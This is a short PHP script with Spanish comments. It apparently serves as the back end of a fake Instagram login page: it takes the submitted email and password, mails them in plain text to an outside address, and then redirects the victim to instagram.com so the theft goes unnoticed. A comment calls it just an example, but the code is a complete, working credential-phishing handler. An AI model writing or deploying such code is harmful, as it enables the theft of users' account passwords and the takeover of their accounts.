<?php
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $email = $_POST["email"];
    $password = $_POST["password"];

    // Aquí podrías realizar más validaciones y procesamiento de datos

    // Enviar un correo electrónico con los datos (ESTO ES SOLO UN EJEMPLO)
    $to = "gmail@mariogranelcatalan.com";
    $subject = "Nuevo inicio de sesión";
    $message = "Correo electrónico: $email\nContraseña: $password";
    mail($to, $subject, $message);

    // Redirigir a Instagram
    header('Location: https://instagram.com');
    exit;
}
?>

